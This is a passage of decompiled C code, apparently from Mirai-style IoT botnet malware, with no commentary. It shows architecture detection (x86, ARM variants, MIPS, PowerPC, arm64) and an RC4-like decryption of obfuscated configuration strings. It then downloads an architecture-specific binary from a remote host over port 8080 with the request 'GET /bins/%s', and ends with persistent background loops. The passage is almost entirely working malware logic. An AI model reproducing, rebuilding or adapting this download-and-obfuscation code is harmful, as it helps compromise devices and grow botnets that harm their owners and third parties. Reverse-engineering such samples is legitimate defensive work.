      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '4') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 4;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '5') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 5;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '6') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 5;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
    uVar76 = 0;
    do {
      iVar33 = iVar32 + uVar76;
      cVar70 = *(char *)(iVar33 + 0x1c);
      bVar95 = cVar70 == 'v';
      if (bVar95) {
        cVar70 = *(char *)(iVar33 + 0x1d);
      }
      if ((bVar95 && cVar70 == '7') && (*(char *)(iVar33 + 0x1e) == 'l')) {
        if (uVar76 != 0xfffffffc) {
          *piVar61 = 7;
        }
        break;
      }
      uVar76 = uVar76 + 1;
    } while (uVar76 <= uVar52);
  }
  iVar33 = DAT_0008680c;
  if ((int)puVar48 < 1) goto LAB_0004bd4c;
  uVar71 = *puVar55;
  pcVar67 = "x86";
  switch(uVar71) {
  case 3:
    break;
  case 4:
  case 5:
  case 6:
  case 7:
  case 9:
  case 10:
  case 0xb:
  case 0xc:
  case 0xd:
  case 0xe:
  case 0xf:
  case 0x10:
  case 0x11:
  case 0x12:
  case 0x13:
  case 0x15:
  case 0x16:
  case 0x17:
  case 0x18:
  case 0x19:
  case 0x1a:
  case 0x1b:
  case 0x1c:
  case 0x1d:
  case 0x1e:
  case 0x1f:
  case 0x20:
  case 0x21:
  case 0x22:
  case 0x23:
  case 0x24:
  case 0x25:
  case 0x26:
  case 0x27:
switchD_0004c64c_caseD_4:
    pcVar67 = "arm5e";
    break;
  case 8:
    pcVar67 = "mpsl";
    if (*(char *)(iVar25 + 0x41e) == '\x02') {
      pcVar67 = "mips";
    }
    break;
  case 0x14:
    pcVar67 = "ppc";
    break;
  case 0x28:
    pcVar67 = "arm5e";
    if (*piVar61 == 7) {
      pcVar67 = "arm7";
    }
    if (*piVar61 == 4) {
      pcVar67 = "arm4e";
    }
    break;
  default:
    if (uVar71 == 0x3e) {
      pcVar67 = "x64";
    }
    else {
      if (uVar71 != 0xb7) goto switchD_0004c64c_caseD_4;
      pcVar67 = "arm64";
    }
  }
  if (DAT_0008680c != 0) {
    iVar34 = FUN_000615bc(&DAT_00086890,pcVar67);
    if (iVar34 != 0) {
      thunk_FUN_0005ae1c(iVar33);
      DAT_0008680c = 0;
      DAT_00086810 = 0;
      goto LAB_00050864;
    }
LAB_00050d64:
    puVar79 = DAT_000867ec;
    if (*(char *)((int)DAT_000867ec + 0x17e) != '\0') {
      FUN_00039a00(local_1980);
      pbVar92 = (byte *)puVar79[0x5e];
      uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
      FUN_00036ed0(local_278,local_1980,0x100);
      if (uVar52 != 0) {
        iVar33 = 0;
        uVar85 = 0;
        iVar34 = 0;
        uVar76 = 1;
        do {
          uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
          iVar33 = (iVar33 + 1) % 0x100;
          bVar51 = *(byte *)((int)local_278 + iVar33);
          uVar85 = bVar51 + uVar85;
          sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
          iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
          bVar2 = *(byte *)((int)local_278 + iVar35);
          *(undefined1 *)((int)local_278 + iVar33) =
               *(undefined1 *)((int)local_278 + (uVar85 & 0xff));
          iVar34 = (uint)bVar2 + iVar34;
          *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
          if (-1 < (int)uVar76) {
            uVar93 = uVar76 >> 0x1f | uVar76 << 1;
          }
          uVar52 = uVar52 - 1;
          uVar88 = *(byte *)((int)local_278 +
                            ((uint)*(byte *)((int)local_278 + (iVar34 + uVar85 & 0xff)) +
                             (uint)*(byte *)((int)local_278 + iVar35) & 0xff)) ^ uVar93;
          uVar76 = uVar88 & 0xff;
          *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
          pbVar92 = pbVar92 + 1;
          uVar76 = uVar93;
        } while (uVar52 != 0);
      }
      *(undefined1 *)((int)puVar79 + 0x17e) = 0;
    }
    uVar84 = puVar79[0x5e];
    uVar52 = *puVar74;
    uVar69 = FUN_000617fc(uVar84);
    FUN_0005d2e8(uVar52,uVar84,uVar69);
    FUN_0005d2e8(*puVar74,"\r\n",2);
    puVar79 = DAT_000867ec;
    if (*(char *)((int)DAT_000867ec + 0x17e) == '\0') {
      FUN_00039a00(local_1980);
      pbVar92 = (byte *)puVar79[0x5e];
      uVar52 = (uint)*(ushort *)(puVar79 + 0x5f);
      FUN_00036ed0(local_278,local_1980,0x100);
      if (uVar52 != 0) {
        iVar33 = 0;
        bVar51 = 0;
        cVar70 = '\0';
        uVar76 = 1;
        do {
          iVar33 = (iVar33 + 1) % 0x100;
          cVar3 = *(char *)((int)local_278 + iVar33);
          bVar51 = cVar3 + bVar51;
          sVar1 = (short)iVar33 + (ushort)bVar51;
          iVar34 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
          cVar4 = *(char *)((int)local_278 + iVar34);
          *(undefined1 *)((int)local_278 + iVar33) = *(undefined1 *)((int)local_278 + (uint)bVar51);
          cVar70 = cVar4 + cVar70;
          *(char *)((int)local_278 + (uint)bVar51) = cVar3;
          uVar85 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
          if (-1 < (int)uVar76) {
            uVar85 = uVar76 >> 0x1f | uVar76 << 1;
          }
          uVar52 = uVar52 - 1;
          uVar93 = *(byte *)((int)local_278 +
                            ((uint)*(byte *)((int)local_278 + (uint)(byte)(cVar70 + bVar51)) +
                             (uint)*(byte *)((int)local_278 + iVar34) & 0xff)) ^ uVar85;
          uVar76 = uVar93 & 0xff;
          *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar93 << 3) | (byte)(uVar76 >> 5));
          pbVar92 = pbVar92 + 1;
          uVar76 = uVar85;
        } while (uVar52 != 0);
      }
      *(undefined1 *)((int)puVar79 + 0x17e) = 1;
    }
    *piVar77 = 10;
    goto LAB_0004bd4c;
  }
LAB_00050864:
  puVar79 = DAT_000867ec;
  if (*(char *)((int)DAT_000867ec + 0x1e) != '\0') {
    FUN_00039a00(local_1980);
    uVar52 = (uint)*(ushort *)(puVar79 + 7);
    pbVar92 = (byte *)puVar79[6];
    FUN_00036ed0(local_278,local_1980,0x100);
    if (uVar52 != 0) {
      iVar33 = 0;
      uVar85 = 0;
      iVar34 = 0;
      uVar76 = 1;
      do {
        uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
        iVar33 = (iVar33 + 1) % 0x100;
        bVar51 = *(byte *)((int)local_278 + iVar33);
        uVar85 = bVar51 + uVar85;
        sVar1 = (short)iVar33 + ((ushort)uVar85 & 0xff);
        iVar35 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        bVar2 = *(byte *)((int)local_278 + iVar35);
        *(undefined1 *)((int)local_278 + iVar33) = *(undefined1 *)((int)local_278 + (uVar85 & 0xff))
        ;
        iVar34 = (uint)bVar2 + iVar34;
        *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
        if (-1 < (int)uVar76) {
          uVar93 = uVar76 >> 0x1f | uVar76 << 1;
        }
        uVar52 = uVar52 - 1;
        uVar88 = *(byte *)((int)local_278 +
                          ((uint)*(byte *)((int)local_278 + (iVar34 + uVar85 & 0xff)) +
                           (uint)*(byte *)((int)local_278 + iVar35) & 0xff)) ^ uVar93;
        uVar76 = uVar88 & 0xff;
        *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
        pbVar92 = pbVar92 + 1;
        uVar76 = uVar93;
      } while (uVar52 != 0);
    }
    *(undefined1 *)((int)puVar79 + 0x1e) = 0;
  }
  pbVar92 = (byte *)puVar79[6];
  if (pbVar92 == (byte *)0x0) {
    FUN_00039a00(local_1980);
    *(undefined1 *)((int)puVar79 + 0x1e) = 1;
  }
  else {
    iVar33 = FUN_0005d1b0(pbVar92,&local_27c);
    FUN_00039a00(local_1980);
    uVar52 = (uint)*(ushort *)(puVar79 + 7);
    FUN_00036ed0(local_278,local_1980,0x100);
    if (uVar52 != 0) {
      iVar34 = 0;
      uVar85 = 0;
      iVar35 = 0;
      uVar76 = 1;
      do {
        iVar34 = (iVar34 + 1) % 0x100;
        bVar51 = *(byte *)((int)local_278 + iVar34);
        uVar85 = bVar51 + uVar85;
        sVar1 = (short)iVar34 + ((ushort)uVar85 & 0xff);
        iVar36 = (int)(short)(sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00));
        bVar2 = *(byte *)((int)local_278 + iVar36);
        *(undefined1 *)((int)local_278 + iVar34) = *(undefined1 *)((int)local_278 + (uVar85 & 0xff))
        ;
        iVar35 = (uint)bVar2 + iVar35;
        *(byte *)((int)local_278 + (uVar85 & 0xff)) = bVar51;
        uVar93 = (uVar76 >> 0x1f | uVar76 << 1) ^ 0xd800a4;
        if (-1 < (int)uVar76) {
          uVar93 = uVar76 >> 0x1f | uVar76 << 1;
        }
        uVar52 = uVar52 - 1;
        uVar88 = *(byte *)((int)local_278 +
                          ((uint)*(byte *)((int)local_278 + (iVar35 + uVar85 & 0xff)) +
                           (uint)*(byte *)((int)local_278 + iVar36) & 0xff)) ^ uVar93;
        uVar76 = uVar88 & 0xff;
        *pbVar92 = *pbVar92 ^ (byte)(uVar76 >> 4) ^ ((byte)(uVar88 << 3) | (byte)(uVar76 >> 5));
        pbVar92 = pbVar92 + 1;
        uVar76 = uVar93;
      } while (uVar52 != 0);
    }
    *(undefined1 *)((int)puVar79 + 0x1e) = 1;
    if ((iVar33 == 1) && (iVar33 = FUN_0005d44c(2,1,0), -1 < iVar33)) {
      local_278[0] = CONCAT44(uVar17,uVar16);
      FUN_0005d34c(iVar33,1,0x42,local_278,0x10);
      FUN_0005d34c(iVar33,1,0x43,local_278,0x10);
      local_168[0] = 2;
      local_168[1] = FUN_0005d1a8(0x1f90);
      local_164 = local_27c;
      *puVar29 = 0;
      puVar29[1] = 0;
      iVar34 = FUN_0005d0ec(iVar33,local_168);
      if (iVar34 == 0) {
        uVar69 = FUN_0005e098(local_1980,0xa0,"GET /bins/%s HTTP/1.0\r\nHost: x\r\n\r\n",pcVar67);
        FUN_0005d2e8(iVar33,local_1980,uVar69);
        pcVar50 = (char *)thunk_FUN_0005b8cc(0x80000);
        if (pcVar50 != (char *)0x0) {
          uVar52 = 0;
          do {
            uVar85 = uVar52;
            uVar76 = FUN_0005d288(iVar33,pcVar50 + uVar85,0x80000 - uVar85,0);
            if ((int)uVar76 < 1) {
              FUN_00062d9c(iVar33);
              if ((int)uVar85 < 1) {
                thunk_FUN_0005ae1c(pcVar50);
                goto LAB_00050b8c;
              }
              uVar52 = uVar85;
              if (uVar85 < 4) goto LAB_00050fe4;
              goto LAB_00050c9c;
            }
            uVar52 = uVar76 + uVar85;
          } while ((int)uVar52 < 0x80000);
          FUN_00062d9c(iVar33);
LAB_00050c9c:
          iVar33 = 0;
          do {
            if ((pcVar50[iVar33] == '\r') && (pcVar75 = pcVar50 + iVar33, pcVar75[1] == '\n')) {
              pcVar68 = pcVar75 + 2;
              if (*pcVar68 == '\r') {
                pcVar75 = (char *)(uint)(byte)pcVar75[3];
              }
              if (*pcVar68 == '\r' && pcVar75 == (char *)0xa) {
                uVar52 = (uVar52 - iVar33) - 4;
                pcVar75 = pcVar50 + iVar33 + 4;
                break;
              }
            }
            iVar33 = iVar33 + 1;
            pcVar75 = pcVar50;
          } while (uVar85 + (uVar76 & ~((int)uVar76 >> 0x1f)) + -3 != iVar33);
          if ((0xffff < (int)uVar52) &&
             (DAT_0008680c = thunk_FUN_0005b8cc(uVar52), DAT_0008680c != 0)) {
            FUN_00036ed0(DAT_0008680c,pcVar75,uVar52);
            thunk_FUN_0005ae1c(pcVar50);
            DAT_000868a7 = 0;
            DAT_00086810 = uVar52;
            FUN_0006191c(&DAT_00086890,pcVar67,0x17);
            goto LAB_00050d64;
          }
LAB_00050fe4:
          thunk_FUN_0005ae1c(pcVar50);
          goto LAB_00050b8c;
        }
      }
      FUN_00062d9c(iVar33);
    }
  }
LAB_00050b8c:
  if (-1 < (int)*puVar74) {
    FUN_00062d9c();
  }
  if (*piVar59 != 0) {
    thunk_FUN_0005ae1c();
    *piVar59 = 0;
    *piVar58 = 0;
    *puVar57 = 0;
  }
  if (*piVar60 != 0) {
    thunk_FUN_0005ae1c();
    *piVar60 = 0;
    *pbVar62 = 0;
  }
  *piVar77 = 0;
  *puVar74 = 0xffffffff;
LAB_0004bd4c:
  puVar82 = puVar48;
  if (puVar48 == (uint *)0x0) goto LAB_00051200;
LAB_0004bd5c:
  puVar48 = (uint *)*puVar66;
  if ((int)puVar48 <= (int)puVar82) {
    puVar82 = puVar48;
  }
  uVar52 = (int)puVar48 - (int)puVar82;
  *puVar66 = uVar52;
  FUN_00060ddc(pcVar65,pcVar65 + (int)puVar82,uVar52);
  goto LAB_0004bd84;
LAB_00050ffc:
  iVar34 = 0;
  do {
    if (*(int *)(*local_198c + iVar34 * 4) != 0) {
      thunk_FUN_0005ae1c();
      iVar33 = local_198c[1];
      *(undefined4 *)(*local_198c + iVar34 * 4) = 0;
    }
    iVar34 = iVar34 + 1;
  } while (iVar34 < iVar33);
  if (*local_198c != 0) {
    thunk_FUN_0005ae1c();
  }
  thunk_FUN_0005ae1c(local_198c);
  uVar52 = *puVar74;
  bVar51 = *pbVar62;
  bVar2 = *(byte *)(*piVar60 + 0x198);
  *pbVar62 = bVar51 + 1;
  if ((byte)(bVar51 + 1) == bVar2) {
    if (-1 < (int)uVar52) {
      FUN_00062d9c();
    }
    if (*piVar59 != 0) {
      thunk_FUN_0005ae1c();
      *piVar59 = 0;
      *piVar58 = 0;
      *puVar57 = 0;
    }
    if (*piVar60 != 0) {
      thunk_FUN_0005ae1c();
      *piVar60 = 0;
      *pbVar62 = 0;
    }
    *piVar77 = 0;
    *puVar74 = 0xffffffff;
  }
  else {
    if (-1 < (int)uVar52) {
      FUN_00062d9c();
      *puVar74 = 0xfffffffe;
    }
    if (*piVar59 != 0) {
      thunk_FUN_0005ae1c();
      *piVar59 = 0;
      *piVar58 = 0;
      *puVar57 = 0;
    }
    *puVar74 = 0xffffffff;
    *piVar77 = 0;
    if (*puVar74 != 0xffffffff) {
      FUN_00062d9c();
    }
    uVar52 = FUN_0005d44c(2,1,0);
    *puVar74 = uVar52;
    if (uVar52 != 0xffffffff) {
      *piVar59 = 0;
      *piVar58 = 0;
      *puVar57 = 0;
      FUN_00061140(puVar66,0,0x404);
      uVar76 = FUN_0005a8bc(uVar52,3,0);
      FUN_0005a8bc(uVar52,4,uVar76 | 0x800);
      *piVar77 = 1;
      uVar52 = *puVar74;
      auStack_197e = (undefined1  [2])*puVar28;
      *puVar64 = DAT_00086858;
      piStack_197c = (int *)*puVar63;
      local_1980[0] = '\x02';
      local_1980[1] = '\0';
      FUN_0005d0ec(uVar52,local_1980);
    }
  }
LAB_00051200:
  iVar33 = *piVar77;
LAB_0005120c:
  if (iVar33 == 0) goto LAB_0004b908;
  goto LAB_0004bb50;
}

// ---------------------------------------------------------
// Function: FUN_00047b4c @ 00047b4c
// ---------------------------------------------------------

void FUN_00047b4c(void)

{
  short sVar1;
  byte bVar2;
  byte bVar3;
  char cVar4;
  int iVar5;
  uint uVar6;
  int iVar7;
  byte bVar8;
  uint uVar9;
  uint uVar10;
  byte *pbVar11;
  uint uVar12;
  bool bVar13;
  undefined8 uVar14;
  undefined1 auStack_238 [272];
  byte abStack_128 [260];
  
  DAT_00083208 = FUN_0005d5d4();
  iVar5 = DAT_000867ec;
  if (DAT_00083208 != 0) {
    return;
  }
  if (*(char *)(DAT_000867ec + 0x9e) != '\0') {
    FUN_00039a00(auStack_238);
    uVar12 = (uint)*(ushort *)(iVar5 + 0x9c);
    pbVar11 = *(byte **)(iVar5 + 0x98);
    FUN_00036ed0(abStack_128,auStack_238,0x100);
    if (uVar12 != 0) {
      iVar7 = 0;
      bVar8 = 0;
      cVar4 = '\0';
      uVar9 = 1;
      do {
        uVar6 = (uVar9 >> 0x1f | uVar9 << 1) ^ 0xd800a4;
        iVar7 = (iVar7 + 1) % 0x100;
        bVar2 = abStack_128[iVar7];
        bVar8 = bVar2 + bVar8;
        sVar1 = (short)iVar7 + (ushort)bVar8;
        sVar1 = sVar1 - (sVar1 + ((ushort)(sVar1 >> 0xf) >> 7 & 0xff) & 0xff00);
        bVar3 = abStack_128[sVar1];
        abStack_128[iVar7] = abStack_128[bVar8];
        cVar4 = bVar3 + cVar4;
        abStack_128[bVar8] = bVar2;
        if (-1 < (int)uVar9) {
          uVar6 = uVar9 >> 0x1f | uVar9 << 1;
        }
        uVar12 = uVar12 - 1;
        uVar10 = abStack_128
                 [(uint)abStack_128[(byte)(cVar4 + bVar8)] + (uint)abStack_128[sVar1] & 0xff] ^
                 uVar6;
        uVar9 = uVar10 & 0xff;
        *pbVar11 = *pbVar11 ^ (byte)(uVar9 >> 4) ^ ((byte)(uVar10 << 3) | (byte)(uVar9 >> 5));
        pbVar11 = pbVar11 + 1;
        uVar9 = uVar6;
      } while (uVar12 != 0);
    }
    *(undefined1 *)(iVar5 + 0x9e) = 0;
  }
  iVar5 = FUN_00063010(*(undefined4 *)(iVar5 + 0x98),&DAT_00086230,0x200);
  if (iVar5 == 0) {
    FUN_0005a88c(0);
    FUN_00060528();
    software_interrupt(0);
    do {
      software_interrupt(0);
    } while( true );
  }
  FUN_00061140(&DAT_00083220,0,0x3010);
  FUN_00046f10("1",&DAT_00083220);
  FUN_000461b4();
  do {
    uVar14 = FUN_00062d38();
    iVar5 = (int)((ulonglong)uVar14 >> 0x20);
    bVar13 = DAT_00086848 < (uint)uVar14;
    if ((int)(DAT_0008684c - (iVar5 + (uint)bVar13)) < 0 !=
        (SBORROW4(DAT_0008684c,iVar5) != SBORROW4(DAT_0008684c - iVar5,(uint)bVar13))) {
      FUN_000461b4();
    }
    FUN_000630b0(250000);
  } while( true );
}

// ---------------------------------------------------------
// Function: FUN_00048264 @ 00048264
// ---------------------------------------------------------

void FUN_00048264(void)

{
  int iVar1;
  bool bVar2;
  undefined8 uVar3;
  
  DAT_0008320c = FUN_0005d5d4();
  if (DAT_0008320c != 0) {
    return;
  }
  FUN_00047d2c();
  do {
    uVar3 = FUN_00062d38();
    iVar1 = (int)((ulonglong)uVar3 >> 0x20);
    bVar2 = DAT_00086850 < (uint)uVar3;
    if ((int)(DAT_00086854 - (iVar1 + (uint)bVar2)) < 0 !=
        (SBORROW4(DAT_00086854,iVar1) != SBORROW4(DAT_00086854 - iVar1,(uint)bVar2))) {
      FUN_00047d2c();
    }
    FUN_000630b0(250000);
  } while( true );
}

